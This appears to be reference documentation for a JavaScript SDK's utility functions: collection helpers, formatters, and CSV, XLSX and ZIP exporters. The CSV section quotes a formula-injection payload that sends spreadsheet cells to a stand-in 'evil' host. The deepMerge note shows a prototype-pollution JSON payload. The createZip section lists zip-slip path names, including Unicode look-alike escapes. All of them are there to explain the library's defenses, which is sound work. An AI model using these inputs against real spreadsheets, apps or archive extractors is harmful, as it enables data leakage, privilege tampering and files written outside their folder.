# Utilities

A collection of pure, React-free functions for the tedious everyday chores — grouping lists, merging objects, debouncing callbacks, formatting bytes. Everything is imported straight from `tempest-react-sdk` and runs in any JS environment (browser, Node, worker).

```ts
import { groupBy, pick, debounce, formatBytes } from "tempest-react-sdk";
```

!!! tip "Tree-shaking"
    Every function is an independent named export. Import only what you use — your app's bundler drops the rest.

---

<!-- gallery:utils -->
[![Formatters in the gallery](assets/gallery/utils.webp)](gallery.md)

*Section `utils` of the [gallery](gallery.md) — run it locally to interact.*
<!-- /gallery -->

## Arrays

Collection helpers that **never mutate** the input — they always return a new array (or object).

| Function                   | Signature                                                   | What it does                                                  |
| -------------------------- | ----------------------------------------------------------- | ------------------------------------------------------------- |
| `groupBy(items, key)`      | `<T, K>(items: T[], key: (item: T) => K) => Record<K, T[]>` | Groups items into buckets keyed by the result of `key`.       |
| `uniqueBy(items, key)`     | `<T>(items: T[], key: (item: T) => unknown) => T[]`         | Removes duplicates, keeping the first occurrence of each key. |
| `chunk(items, size)`       | `<T>(items: T[], size: number) => T[][]`                    | Splits the list into chunks of at most `size` items.          |
| `range(start, end, step?)` | `(start: number, end: number, step?: number) => number[]`   | Builds a numeric range `[start, end)` with step `step` (1).   |

```ts
import { groupBy, uniqueBy, chunk, range } from "tempest-react-sdk";

groupBy([1, 2, 3, 4], (n) => (n % 2 === 0 ? "even" : "odd"));
// { odd: [1, 3], even: [2, 4] }

uniqueBy(
  [
    { id: 1, v: "a" },
    { id: 1, v: "b" },
    { id: 2, v: "c" },
  ],
  (u) => u.id,
);
// [{ id: 1, v: "a" }, { id: 2, v: "c" }]

chunk([1, 2, 3, 4, 5], 2); // [[1, 2], [3, 4], [5]]

range(0, 5); // [0, 1, 2, 3, 4]
range(0, 10, 2); // [0, 2, 4, 6, 8]
range(5, 0, -1); // [5, 4, 3, 2, 1]
```

!!! warning "`chunk` requires `size >= 1`"
    Calling `chunk(items, 0)` throws `RangeError`. `range` with a wrong-direction (or `0`) step returns `[]` instead of throwing.

---

## Objects

Immutable copies and recursive merge. None of these functions mutate the input.

| Function                 | Signature                                                 | What it does                                                    |
| ------------------------ | --------------------------------------------------------- | --------------------------------------------------------------- |
| `pick(obj, keys)`        | `<T, K extends keyof T>(obj: T, keys: K[]) => Pick<T, K>` | New object with only the requested keys (missing keys skipped). |
| `omit(obj, keys)`        | `<T, K extends keyof T>(obj: T, keys: K[]) => Omit<T, K>` | New object without the listed keys.                             |
| `deepMerge(target, src)` | `<T>(target: T, source: DeepPartial<T>) => T`             | Recursive merge of plain objects; arrays/instances replace.     |
| `isEmpty(value)`         | `(value: unknown) => boolean`                             | `true` for `null`, `""`, `[]`, `{}`, empty `Map`/`Set`.         |

```ts
import { pick, omit, deepMerge, isEmpty } from "tempest-react-sdk";

pick({ id: 1, name: "Ana", age: 30 }, ["id", "name"]);
// { id: 1, name: "Ana" }

omit({ id: 1, name: "Ana", age: 30 }, ["age"]);
// { id: 1, name: "Ana" }

interface Settings {
  a: number;
  nested: { x: number; y: number; z?: number };
}

const base: Settings = { a: 1, nested: { x: 1, y: 2 } };

deepMerge(base, { nested: { y: 20, z: 30 } });
// { a: 1, nested: { x: 1, y: 20, z: 30 } }

isEmpty(0); // false — numbers are never "empty"
isEmpty(false); // false
isEmpty(""); // true
```

!!! info "`deepMerge` does not merge arrays"
    Arrays and non-plain values (dates, class instances, primitives) **replace** the whole `target` value — there is no element-by-element merge. `deepMerge({ tags: ["a", "b"] }, { tags: ["c"] })` yields `{ tags: ["c"] }`.

---

!!! check "`deepMerge` skips `__proto__`, `constructor` and `prototype`"
    Assigning `result["__proto__"]` does not create a key: it **replaces the result's prototype**. A settings JSON carrying `{"__proto__": {"isAdmin": true}}` produced an object whose `isAdmin` read `true` through inheritance while `Object.keys` showed nothing. No global prototype was touched; the three keys are now skipped, at every level.

## Type guards

Safe type narrowing. They pair nicely with `Array.prototype.filter` and exhaustive `switch` statements.

| Function                       | Signature                                              | What it does                                                 |
| ------------------------------ | ------------------------------------------------------ | ------------------------------------------------------------ |
| `isDefined(value)`             | `<T>(value: T \| null \| undefined) => value is T`     | `true` when the value is neither `null` nor `undefined`.     |
| `isString(value)`              | `(value: unknown) => value is string`                  | `true` for a string primitive.                               |
| `isNumber(value)`              | `(value: unknown) => value is number`                  | `true` for a number, **excluding** `NaN`.                    |
| `isPlainObject(value)`         | `(value: unknown) => value is Record<string, unknown>` | `true` only for an object literal (not array/date/instance). |
| `assertNever(value, message?)` | `(value: never, message?: string) => never`            | Always throws — marks unreachable code paths.                |

```ts
import { isDefined, isNumber, assertNever } from "tempest-react-sdk";

const xs: (number | null)[] = [1, null, 2];
const clean: number[] = xs.filter(isDefined); // [1, 2] — type already narrowed

isNumber(NaN); // false
isNumber("42"); // false

type Shape = "circle" | "square";
function area(shape: Shape): number {
  switch (shape) {
    case "circle":
      return 1;
    case "square":
      return 2;
    default:
      return assertNever(shape); // compile error if a case is forgotten
  }
}
```

!!! tip "`assertNever` is an exhaustiveness check"
    Use it in the `default` branch of a `switch`. If you add a new union member and forget to handle it, TypeScript complains at compile time — and the runtime fails loudly if something slips through.

---

## Functions

Execution-control wrappers. `debounce` and `throttle` expose `.cancel()`.

| Function             | Signature                                                                      | What it does                                                         |
| -------------------- | ------------------------------------------------------------------------------ | -------------------------------------------------------------------- |
| `debounce(fn, wait)` | `<A>(fn: (...a: A) => void, wait: number) => ((...a: A) => void) & { cancel }` | Delays `fn` until `wait` ms with no new calls (trailing-edge).       |
| `throttle(fn, wait)` | `<A>(fn: (...a: A) => void, wait: number) => ((...a: A) => void) & { cancel }` | Runs at most once per `wait` ms (leading + trailing edge).           |
| `once(fn)`           | `<A, R>(fn: (...a: A) => R) => (...a: A) => R`                                 | Runs `fn` only on the first call; afterwards returns the cache.      |
| `memoizeOne(fn)`     | `<A, R>(fn: (...a: A) => R) => (...a: A) => R`                                 | Memoizes only the most recent call (args compared with `Object.is`). |

```ts
import { debounce, throttle, once, memoizeOne } from "tempest-react-sdk";

const save = debounce((q: string) => search(q), 300);
save("a");
save("ab");
save("abc"); // only "abc" runs after 300ms
save.cancel(); // cancels the pending call

const onScroll = throttle(() => render(), 200);
window.addEventListener("scroll", onScroll);

const init = once(() => expensiveSetup());
init(); // runs
init(); // returns the same result, no re-run

const select = memoizeOne((a: number, b: number) => a + b);
select(1, 2); // computes 3
select(1, 2); // cached 3
select(2, 2); // recomputes 4
```

!!! note "`memoizeOne` remembers only the last call"
    Unlike an LRU cache — any different argument list recomputes and replaces the cache. Ideal for selectors derived from props.

---

## Promises

| Function                         | Signature                                                              | What it does                                                    |
| -------------------------------- | ---------------------------------------------------------------------- | --------------------------------------------------------------- |
| `sleep(ms)`                      | `(ms: number) => Promise<void>`                                        | Resolves after `ms` milliseconds.                               |
| `withTimeout(promise, ms, msg?)` | `<T>(promise: Promise<T>, ms: number, message?: string) => Promise<T>` | Races `promise` against a timeout; rejects with `TimeoutError`. |

```ts
import { sleep, withTimeout } from "tempest-react-sdk";

await sleep(500); // pauses for half a second

try {
  await withTimeout(fetch("/slow"), 3000, "request too slow");
} catch (error) {
  // error.name === "TimeoutError" when the 3s elapsed
}
```

---

## IDs

| Function            | Signature                     | What it does                                                         |
| ------------------- | ----------------------------- | -------------------------------------------------------------------- |
| `randomId(prefix?)` | `(prefix?: string) => string` | Collision-resistant id (uses `crypto.randomUUID()` with a fallback). |

```ts
import { randomId } from "tempest-react-sdk";

randomId(); // "9f1c2b3a-..." (uuid) or "lq3f8k-4a9z1" (fallback)
randomId("user"); // "user-9f1c2b3a-..."
```

!!! tip "Great for UI keys"
    Use it for client-generated lists when there is no stable id from the server. For persisted ids, prefer the real backend id.

---

## Strings

| Function                          | Signature                                                      | What it does                                            |
| --------------------------------- | -------------------------------------------------------------- | ------------------------------------------------------- |
| `capitalize(value)`               | `(value: string) => string`                                    | Uppercases only the first character.                    |
| `camelCase(value)`                | `(value: string) => string`                                    | Converts to `camelCase`.                                |
| `kebabCase(value)`                | `(value: string) => string`                                    | Converts to `kebab-case` (also splits `camelCase`).     |
| `pluralize(count, singular, pl?)` | `(count: number, singular: string, plural?: string) => string` | Picks singular/plural by count (returns the word only). |

```ts
import { capitalize, camelCase, kebabCase, pluralize } from "tempest-react-sdk";

capitalize("hello world"); // "Hello world"

camelCase("foo-bar_baz"); // "fooBarBaz"
camelCase("API response"); // "apiResponse"

kebabCase("helloWorld"); // "hello-world"
kebabCase("APIResponse"); // "api-response"

pluralize(1, "item"); // "item"
pluralize(3, "item"); // "items"
pluralize(2, "person", "people"); // "people"
```

!!! note "Pre-existing — `slugify` and `truncate`"
    Already in the strings module: `slugify(input)` builds a URL-safe slug (`"São Paulo / Centro"` → `"sao-paulo-centro"`), and `truncate(input, max, suffix?)` cuts text to `max` characters appending `…` (or the given `suffix`).

---

## Numbers

| Function                           | Signature                                      | What it does                                               |
| ---------------------------------- | ---------------------------------------------- | ---------------------------------------------------------- |
| `formatBytes(bytes, decimals?)`    | `(bytes: number, decimals?: number) => string` | Human-readable size in B/KB/MB/GB/TB (base 1024).          |
| `formatCompactNumber(value, loc?)` | `(value: number, locale?: string) => string`   | Compact notation (`1.2K`, `3.4M`) via `Intl.NumberFormat`. |
| `percentOf(part, total)`           | `(part: number, total: number) => number`      | 0–100 percentage, with a zero base returning `0`.          |
| `formatPercent(value, options?)`   | `(value: number, options?: { decimals?: number; mode?: "round" \| "truncate"; locale?: string }) => string` | 0–1 fraction as a percentage; `decimals` defaults to `1`, `mode` to `"round"`, `locale` to `"pt-BR"`. |

```ts
import { formatBytes, formatCompactNumber, clamp } from "tempest-react-sdk";

formatBytes(0); // "0 B"
formatBytes(1536); // "1.5 KB"
formatBytes(1536, 2); // "1.50 KB"

formatCompactNumber(1234); // "1.2K"
formatCompactNumber(5600000); // "5.6M"
formatCompactNumber(1234, "pt-BR"); // "1,2 mil"

formatPercent(0.9874); // "98,7%"
formatPercent(0.9874, { decimals: 2 }); // "98,74%"
formatPercent(0.125, { locale: "en" }); // "12.5%"
formatPercent(0 / 0); // "—"
```

!!! tip "`decimals` is fixed: it pads as well as truncates"
    `formatPercent(0.5, { decimals: 3 })` is `"50,000%"`, not `"50%"`. A column of
    numbers stays aligned, which is the case where the extra place matters — a
    classifier's confidence at 98.7% on a summary card and at 98.74% on a detail
    screen are two different readings of the same number, and the precision belongs
    to the call site.

!!! danger "A non-finite input renders as `—`, not `NaN%`"
    `Intl.NumberFormat` renders `NaN` as `"NaN%"` and `Infinity` as `"∞%"` — a
    division by zero upstream becomes a screen that reads as a bug rather than as
    missing data. `formatPercent` answers `"—"`, matching `formatDurationMs` in
    `/perf`, which already did.

    The pairing with `percentOf` still holds: it takes a **fraction** (0–1), so it
    is `formatPercent(percentOf(a, b) / 100)`.

!!! note "Pre-existing — `clamp`"
    `clamp(value, min, max)` pins a number to the `[min, max]` range (and tolerates `min > max`, swapping the bounds). `clamp(120, 0, 100)` → `100`.

!!! danger "`percentOf` exists because of `NaN%`, not because of the division"
    `(active / total) * 100` with `total === 0` produces `NaN`, and `NaN%` on an empty panel is the most common way a dashboard announces that it has no data yet. `percentOf(5, 0)` is `0`; non-finite inputs are `0` too.
    It does **not** cap at 100 — 150% of a target is real data somebody wants to see.
    Mind the pairing: `formatPercent` takes a **fraction** (0–1), so it reads `formatPercent(percentOf(a, b) / 100)`.

### Truncate instead of round — `mode: "truncate"`

Model confidence is the case where rounding lies: 99.996% at two decimals becomes `"100,00%"`, and the user reads a certainty the model never claimed. `mode: "truncate"` cuts the extra digits toward zero:

```ts
import { formatPercent } from "tempest-react-sdk";

formatPercent(0.99996, { decimals: 2 }); // "100,00%"
formatPercent(0.99996, { decimals: 2, mode: "truncate" }); // "99,99%"
formatPercent(0.57, { decimals: 2, mode: "truncate" }); // "57,00%"
formatPercent(-0.12345, { decimals: 2, mode: "truncate" }); // "-12,34%"
```

!!! danger "`Math.trunc(value * 10000)` gets 573 of 10001 fractions wrong"
    The multiplication rounds **before** the cut: `0.57 * 10000` is `5699.999999999999`, so the naive version shows `"56,99%"` for 57%. Measured over every fraction `i / 10000` from 0 to 1, it is wrong for 573 of the 10001 values at two decimals, and for 3 of 101 at zero decimals (`0.29 * 100` is `28.999999999999996`). The SDK shifts the decimal exponent of the number's string form (`"0.57e4"`), which parses to the exact integer: zero errors on the same grids — pinned in `src/utils/format-percent-truncate.test.ts`.

### Currency from cents — `formatCents` {#format-cents}

Money that travels as integer cents (what `<MoneyInput>`, `<Money>` and every payment gateway hand
you) is formatted straight from the cents, without dividing by 100 first:

```ts
import { formatCents } from "tempest-react-sdk";

formatCents(1234); // "R$ 12,34"
formatCents(null); // "—"
formatCents(null, { fallback: "" }); // "" — to feed an <input>
formatCents(500, { currency: "USD", locale: "en-US" }); // "$5.00"
```

It is the cents sibling of `formatCurrency`, which takes the major unit and is fixed to BRL. A
fractional cent is rounded to the nearest one.

!!! info "Why not `formatCurrency(cents / 100)`"
    The division is a float, and at the top of the safe-integer range it loses the last cent:
    `formatCurrency(9007199254740991 / 100)` gives `R$ 90.071.992.547.409,90`; the digits say
    `,91`. `formatCents` builds the decimal string from the digits (`"90071992547409.91"`) and
    hands it to `Intl.NumberFormat`, which formats a decimal string exactly.

---

## Day label — `relativeDayLabel`

A list grouped by day (messages, history, a statement) needs a "Hoje", "Ontem" or date header. `relativeTime` answers a different question — how much time has passed ("2 horas atrás") —, so the two disagree around midnight, on purpose: at 00:10, a message from 23:50 is "20 min atrás" **and** "Ontem".

```ts
import { relativeDayLabel } from "tempest-react-sdk";

const now = new Date(2026, 4, 16, 10, 0);

relativeDayLabel(new Date(2026, 4, 16, 8, 0), { now }); // "Hoje"
relativeDayLabel("2026-05-15", { now }); // "Ontem"
relativeDayLabel("2026-05-10", { now }); // "10/05/2026"
relativeDayLabel(new Date(2026, 4, 15), { now, locale: "en" }); // "Yesterday"
relativeDayLabel(new Date(2026, 4, 16), { now, labels: { today: "Hoje cedo" } }); // "Hoje cedo"
relativeDayLabel(null); // "—"
```

| Option     | Type                                     | Default                        |
| ---------- | ---------------------------------------- | ------------------------------ |
| `locale`   | `"pt-BR" \| "en"`                        | `"pt-BR"`, same as `relativeTime` |
| `now`      | `Date \| number`                         | `Date.now()`                   |
| `labels`   | `{ today?: string; yesterday?: string }` | `"Hoje"` / `"Ontem"` (or `"Today"` / `"Yesterday"`) |
| `fallback` | `string`                                 | `"—"`                          |

!!! info "Local calendar day, not 24 hours"
    "Yesterday" is the local date before today's, compared by year/month/day in the user's time zone — never `now - 24h`. On a daylight-saving day, which lasts 23 or 25 hours, subtracting 24 hours lands on the wrong day. And `"2026-05-16"` with no time is read as a **local** date: `new Date("2026-05-16")` is UTC midnight, which in UTC-3 is the 15th at 21:00 — the date the backend sent would become "Ontem".

Any other day — tomorrow, the day before yesterday, last year — renders as the date formatted in `locale`. Absent input answers the `fallback` and a value that cannot be parsed answers `""`, like `formatDate`.

---

## Absent values — one answer

Every date field an API returns is nullable (`deleted_at`, `expires_at`, half the `updated_at`s), and every number can be missing. The SDK's formatters answer that one way: **`—`**.

```ts
import { formatCurrency, formatDate, ABSENT_TEXT } from "tempest-react-sdk";

formatCurrency(balance); // "—" when balance is null
formatDate(order.deliveredAt); // "—" when it has not shipped
formatDate(order.deliveredAt, { fallback: "pending" }); // the text is yours

ABSENT_TEXT; // "—", for when your own cell has to match
```

It applies to `formatCurrency`, `formatBytes`, `formatCompactNumber`, `formatPercent`, `formatDate`, `formatDateTime` and `formatTime`. The two that feed an `<input>` — `formatDateForInput` and `formatDateTimeForInput` — answer **`""`**, because that is what an input reads as "no value"; an em dash would arrive as content the user has to delete before typing.

!!! danger "Before 0.66.0, absent became a plausible number"
    Measured on 0.65.0 — what reached the screen for a column the backend left null:

    | input | `formatCurrency` | `formatBytes` | `formatCompactNumber` | `formatDate` |
    | --- | --- | --- | --- | --- |
    | `null` | `"R$ 0,00"` | `"NaN undefined"` | `"0"` | throws `TypeError` |
    | `undefined` | `"R$ NaN"` | `"NaN undefined"` | `"NaN"` | throws `TypeError` |

    The two zeroes are why this is a data-correctness fix rather than a cosmetic one: `NaN` at least **looks** broken, while `R$ 0,00` and `0` are numbers a reader has no way to question — `Intl` coerces `null` to zero, and nobody downstream can tell that from a real zero.

    And `formatDate(null)` **took the screen down**: `null.getTime` is a `TypeError`, so a nullable column produced an error rather than a gap.

!!! tip "Absent and invalid are not the same thing"
    A value that is present and unparseable — a corrupted ISO string — still answers **`""`**, deliberately. While reading a log, "nobody filled this in" and "what they filled in is broken" are different findings, and the second is the one worth chasing. A blank cell and a `—` stop meaning the same thing.

---

## Dates without a time, and times of day — `formatDate`, `formatDateTime`, `formatTime` {#date-without-time}

A backend sends three different shapes, and each formatter reads them as what they are:

```ts
import { formatDate, formatDateTime, formatTime } from "tempest-react-sdk";

formatDate("2026-11-16"); // "16/11/2026" — a `date` column, in any time zone
formatDateTime("2026-11-16T20:30:00Z"); // "16/11/2026, 17:30" in America/Sao_Paulo
formatTime("2026-11-16T20:30:00Z"); // "17:30" in America/Sao_Paulo
formatTime("08:05:00"); // "08:05" — a `time` column, no zone conversion
formatTime("2026-11-16"); // "" — a date without a time has no time to show
```

- **Date without a time** (`yyyy-MM-dd`) is a calendar day, not an instant: it prints as the day it names, in every time zone. A day the month does not have (`"2026-02-30"`) answers `""`.
- **Instant** (a `Date`, or a string with a date **and** a time) is converted to the viewer's time zone.
- **Time of day** (`HH:mm`, `HH:mm:ss`) is only read by `formatTime`, and prints as it came.

!!! danger "Up to 0.92.0, every `date` column showed one day early in Brazil"
    `new Date("2026-11-16")` is **UTC** midnight, which in UTC-3 is the 15th at 21:00. Measured with `TZ=America/Sao_Paulo node -e 'console.log(new Intl.DateTimeFormat("pt-BR").format(new Date("2026-11-16")))'`: `15/11/2026`. `formatDate` showed `15/11/2026`, `formatDateTime` showed `15/11/2026, 21:00`, and the `formatDate` of `createI18n`/`useI18n` was wrong the same way. A date without a time is now formatted in UTC — the same day in every zone — and a `timeZone` passed to the i18n `formatDate` does not move it.

---

## Dates for `<input type="date">` — `formatDateForInput`

`formatDate` produces `dd/MM/yyyy`, which an `<input type="date">` rejects — it insists on `yyyy-MM-dd`. Every form with a date rewrites that slice, and rewrites it wrong.

```ts
import { formatDateForInput } from "tempest-react-sdk";

formatDateForInput(new Date(2026, 4, 16)); // "2026-05-16"
formatDateForInput("2026-05-16"); // "2026-05-16"
formatDateForInput("not a date"); // "" — the input reads it as "no value"
```

!!! danger "`toISOString().slice(0, 10)` gets the day wrong, and only in the evening"
    It is everyone's reflex, and `toISOString` converts to UTC first: in UTC-3, anything after 21:00 reports the **next** day. The form opens on the wrong date only for people working at night, which is the worst kind of bug to reproduce. `formatDateForInput` builds the date from **local** parts.

!!! warning "A `yyyy-MM-dd` string comes back untouched — load-bearing, not a shortcut"
    `new Date("2026-05-16")` is **UTC** midnight, which in UTC-3 is the 15th at 21:00. Without that bypass, handing the input the exact value the backend sent would move it back a day.

---

## Dates and times for `<input type="datetime-local">` — `formatDateTimeForInput`

The sibling of the one above, for the field that stores **when**, not just **which day**. The trap is identical — and here it costs the hour as well as the date.

```ts
import { formatDateTimeForInput } from "tempest-react-sdk";

formatDateTimeForInput(new Date(2026, 4, 16, 14, 30)); // "2026-05-16T14:30"
formatDateTimeForInput("2026-05-16T14:30"); // "2026-05-16T14:30"
formatDateTimeForInput("2026-05-16T14:30:45"); // "2026-05-16T14:30" — seconds dropped
formatDateTimeForInput("not a date"); // "" — the input reads it as "no value"
```

An appointment coming back from the backend as a zoned ISO string fills the field without drifting:

```tsx
import { formatDateTimeForInput } from "tempest-react-sdk";

interface Appointment {
    id: string;
    /** ISO 8601 with an offset, the way the backend serialises it. */
    startsAt: string;
}

export function AppointmentForm({ appointment }: { appointment: Appointment }) {
    return (
        <form method="post">
            <label htmlFor="startsAt">Start</label>
            <input
                id="startsAt"
                name="startsAt"
                type="datetime-local"
                defaultValue={formatDateTimeForInput(appointment.startsAt)}
            />
            <button type="submit">Save</button>
        </form>
    );
}
```

!!! danger "`toISOString().slice(0, 16)` gets the date **and** the hour wrong"
    Same cause as the sibling, bigger blast radius: a 22:00 slot in UTC-3 becomes `2026-05-17T01:00` — the form opens on the next day, in the small hours. `formatDateTimeForInput` builds every part from **local** time.

!!! warning "A **zoned** string does not come back untouched, on purpose"
    `"2026-05-16T14:30"` (naive) is returned as-is. `"2026-05-16T14:30:00Z"` is **not** — it is a different instant from the one it looks like, so it is converted to the local calendar the field has to show. Only the exact `yyyy-MM-ddTHH:mm` shape takes the shortcut.

!!! tip "Seconds are dropped, and that keeps the value honest"
    A `datetime-local` steps by the minute unless the app sets `step`. A `:ss` the field cannot represent would be discarded on the first edit anyway — truncating here makes the rendered value and the submitted value the same.

---

## Spreadsheets `.xlsx` — `writeXlsx`

Exporting data as CSV feels simple until an accent turns into `Ã©` in Excel. `writeXlsx(headers, rows)` builds a single-sheet Office Open XML (`.xlsx`) workbook straight in memory — UTF-8 end to end, so accents survive Excel/LibreOffice/Google Sheets without the CSV BOM fragility. The only dependency is `fflate` (used to deflate the package), already bundled in the SDK.

```ts
import { writeXlsx } from "tempest-react-sdk";

const bytes = writeXlsx(
  ["Name", "Score", "Note"],
  [
    ["Ada", 99, "approved"],
    ["Alan", 87, null], // null becomes an empty cell
  ],
);

const blob = new Blob([bytes], {
  type: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
});
```

- `headers: string[]` — the first (header) row.
- `rows: (string | number | null)[][]` — each value becomes a cell: `number` uses the native `"n"` type (recognised as a number by the spreadsheet app), `null` (or `""`) becomes an empty cell, everything else is an inline string.
- Returns the file bytes as a `Uint8Array`.

The XML is deliberately lean: inline strings (no shared-string table), no styles, no merges. It's a **generic** writer — map your domain records to `headers`/`rows` in your application layer.

!!! tip "From bytes to the user"
    Pair it with [`shareOrDownloadBlob`](./share.en.md#export-a-file-shareordownloadblob): `writeXlsx` → `new Blob([...])` → `shareOrDownloadBlob(blob, "data.xlsx")` opens the native sheet on mobile and downloads on desktop.

---

## `.zip` archives — `createZip`

Exporting "the spreadsheet **and** the photos" is the common case, and a several-MB `.zip` built in one go freezes the screen. `createZip(entries, options)` builds the archive in ~8 ms slices, handing control back to the browser between them — the progress bar moves and scrolling stays smooth. It is the pair of `writeXlsx`, on the same `fflate`.

```ts
import { createZip, shareOrDownloadBlob, writeXlsx } from "tempest-react-sdk";

export async function exportHistory(
  photos: File[],
  onPercent: (percent: number) => void,
): Promise<void> {
  const sheet = writeXlsx(["Animal", "FAMACHA score"], [["Sheep 12", 3]]);

  const zip = await createZip(
    [
      { path: "history.xlsx", data: sheet },
      { path: "readme.txt", data: "Exported by the app — photos under /photos" },
      ...photos.map((photo) => ({ path: `photos/${photo.name}`, data: photo })),
    ],
    { onProgress: ({ loaded, total }) => onPercent(Math.round((loaded / total) * 100)) },
  );

  await shareOrDownloadBlob(zip, "history.zip");
}
```

Piece by piece:

- **`entries`** — `{ path, data, level? }` in archive order. `data` takes a `Blob` (a `File` from an `<input>`), a `Uint8Array` or a `string` (written as UTF-8). `path` uses `/` and must be unique: an empty or repeated path throws `TypeError` before any byte is read. So does a name that would let a naive extractor write outside its target folder (*zip-slip*): a `..` segment, an absolute path (`/x`), a drive letter (`C:/x`, `C:x`), a backslash or a NUL. The same shape written with Unicode look-alikes is refused too (#657): `．．/x` (fullwidth full stop), `..∕x` (division slash), `‥/x`, `..¥x` — an extractor that applies NFKC, or converts the name to the Windows ANSI code page with best-fit mapping, gets the ASCII character back and the name escapes the folder. A look-alike that forms no escape (`recibo ¥1000.pdf`, `a．b.jpg`) goes through as written. A segment made only of dots and spaces (`...`, `.. `, ` `) is refused too (#684): Win32 trims trailing dots and spaces from a segment, and whether `.. ` comes back as `..` depends on the extractor — no real file has that name. The lone `.` (`./leia-me.txt`) still works. Two folds go beyond a table (#885): any non-ASCII character before `:` counts as a drive letter (`Ĉ:evil.exe`, `Ā:/x.txt` — Windows' best-fit tables send 344 characters to an ASCII letter, and Windows cannot create a name with `:` anyway), and combining marks are dropped before the check, as a conversion with `WC_DISCARDNS` does (`..\u0301/x` is a `..` segment; `..\u0301x` is refused too, because OEM 860 writes the combining acute as `/`). The look-alike table comes from `node scripts/gen-zip-best-fit.mjs`, which reads the 15 tables Unicode publishes under `WindowsBestFit` and Windows' 17 OEM pages (`C_<cp>.NLS`, #901): through them `ŠŠsrvŠx` (OEM 860: `\\srv\x`), `..ˊx` (`../x`) and `C…x` (OEM 866: `C:x`) are refused too. That is why a name that **starts** with `Š` at the root (`Škoda.pdf`) is refused — inside a folder (`fotos/Škoda.pdf`) it goes through. `createZip` refuses instead of rewriting the name — only you know what the path was meant to be. Subfolders with `/` (`fotos/a.jpg`) still work.
- **`onProgress({ loaded, total })`** — in **input** bytes. `total` is known before the start (the `Blob` size, the string's UTF-8 bytes), so the percentage is real from the first call; the last one always has `loaded === total`.
- **`level`** — deflate from `0` (store only) to `9`. Defaults to `6`.
- **`signal`** — an `AbortSignal` cancels mid-way; the promise rejects with the signal's `reason`.
- Returns an `application/zip` `Blob`, ready for `shareOrDownloadBlob`.

!!! tip "Photos don't compress twice"
    JPEG, PNG, WebP, MP4, ZIP, XLSX and friends are already compressed. `createZip` **stores** them (level `0`) by extension: deflating them burns CPU and saves nothing. Measured on a 4 MB CSV + 20 × 200 KB of random bytes: 178–275 ms deflating everything, 48–70 ms storing the "photos", with the same archive size (4.11 MB against 4.12 MB). A per-entry `level` beats this rule.

??? info "Technical details: why slices and not a Web Worker"
    `fflate`'s async `zip()` spins up **one worker per file** and copies each file into it. Measured on Node 24 with `fflate` 0.8.3, over the same 8.4 MB, five runs:

    | variant | total | longest stall |
    | --- | --- | --- |
    | `zipSync` | 131–232 ms | 131–232 ms |
    | `zip()` (worker per file) | 576–962 ms | 32–145 ms |
    | `createZip`, all deflated | 178–275 ms | 12–30 ms |
    | `createZip`, photos stored | 48–70 ms | 11–14 ms |

    The worker is about three times slower, stalls longer and only reports progress when a whole file is done. `createZip` uses `fflate`'s streaming `Zip`, fed in 64 KB chunks, and yields through a `MessageChannel` (no 4 ms floor of nested `setTimeout`). `Blob`s are read one at a time, when their turn comes.

    Reproduce with `npm run build && node scripts/bench-zip.mjs 5` (shared machine, load average 13–19 while measuring — hence the wide ranges).

!!! note "Bundle cost"
    `createZip` lives in the root next to `writeXlsx` — no subpath, because `preserveModules` already splits it: `{ cn }` alone stays at 203 B. Importing `{ createZip }` costs 5.62 kB br **with** `fflate` counted; `{ createZip, writeXlsx }` together, 6.71 kB (`npx size-limit`, measured after the name validation of #645).

---

## CSV — `toCsv` and `downloadCsv`

`.xlsx` is the right format for someone who will **open** the spreadsheet. CSV is the right format for someone who will **import** the file into another system — and it is what nearly every admin panel ends up writing by hand, getting the same two things wrong every time: a name with a comma splits the row, and a name with a quote breaks the very quoting that was supposed to protect it.

```ts
import { toCsv, downloadCsv, type CsvColumn } from "tempest-react-sdk";

const COLUMNS: CsvColumn<User>[] = [
  { key: "name", header: "Name" },
  { key: "email", header: "E-mail" },
  { key: "plan", header: "Plan", csv: (u) => u.plan?.label ?? "" },
];

const text = toCsv(users, COLUMNS); // ready-made string
await downloadCsv(users, COLUMNS, "users.csv"); // hand it to the user
```

| Signature | What it does |
| --- | --- |
| `toCsv(rows, columns, options?)` | Returns the whole file as a `string`. |
| `downloadCsv(rows, columns, fileName?, options?)` | Builds the `text/csv;charset=utf-8` blob and passes it to `shareOrDownloadBlob`. |
| `CsvColumn<T>` | `{ key, header, csv? }` |
| `CsvOptions` | `{ delimiter?: "," \| ";", bom?: boolean, neutralizeFormulas?: boolean }` — defaults `","`, `true` and `true`. |

!!! danger "A `DataTable` column does **not** work as-is once it has `render`"
    `DataTableColumn.render` returns a `ReactNode`. Exporting that writes `[object Object]` in exactly the column that holds a badge, a link or a formatted date — the table's most important one. A column **without** `render` is structurally compatible and can be reused; with `render`, give it the `csv` accessor.

!!! check "RFC 4180 escaping, plus the BOM Excel pt-BR insists on"
    A field containing the delimiter, a quote or a line break becomes a quoted field — and, with `neutralizeFormulas` on, so does text holding `,`, `;` or TAB, whatever the delimiter (see below) —, and each inner quote is doubled. Rows terminate with `\r\n`. The BOM is on by default because without it Excel on a pt-BR install reads UTF-8 as Latin-1 and every accent turns into mojibake.

!!! check "Formulas become text by default (CSV injection)"
    A text field starting with `=`, `+`, `-`, `@`, TAB or CR is treated as the start of a **formula** by the OWASP list — Excel and Google Sheets read it that way; LibreOffice 26.2 only evaluated `=` (table below). Opening the file evaluates the formula. A user name `=HYPERLINK("https://evil/?d="&A1,"view")` becomes a link that leaks the other cells. So `toCsv` and `downloadCsv` prefix `'` to those fields, as OWASP recommends: LibreOffice 26.2 imported `=1+2` as the formula `of:=1+2` (value `3`) before, and as the text `'=1+2` after.

    Numbers are left alone: a `number` cell, or text that is only a number (`"-5"`, `"-1.234,56"`, `"+42"`), cannot be a formula — and prefixing it would turn every negative amount in the report into text. A lone `"-"` is left alone too: it is the "no value" placeholder and has no operand to become a formula. The cost is the visible `'` in neutralized text. If the file feeds another system's importer rather than a person's spreadsheet, turn it off with `{ neutralizeFormulas: false }` and the bytes go out as they came.

How each input is read, measured by converting the CSV with LibreOffice 26.2 headless (`soffice --headless --infilter="CSV:59,34,76,1" --convert-to fods`) and reading each cell's `table:formula`:

| Input | Without prefix (`neutralizeFormulas: false`) | With prefix (default) |
| --- | --- | --- |
| `=1+2` | formula, value `3` | text `'=1+2` |
| `=HYPERLINK("http://…/?d="&A1,"x")` | formula | text |
| `+55 (11) 99999-9999` | text | text `'+55 (11) 99999-9999` |
| `@maria` | text | text `'@maria` |
| `-` | text | text `-` (exempt) |
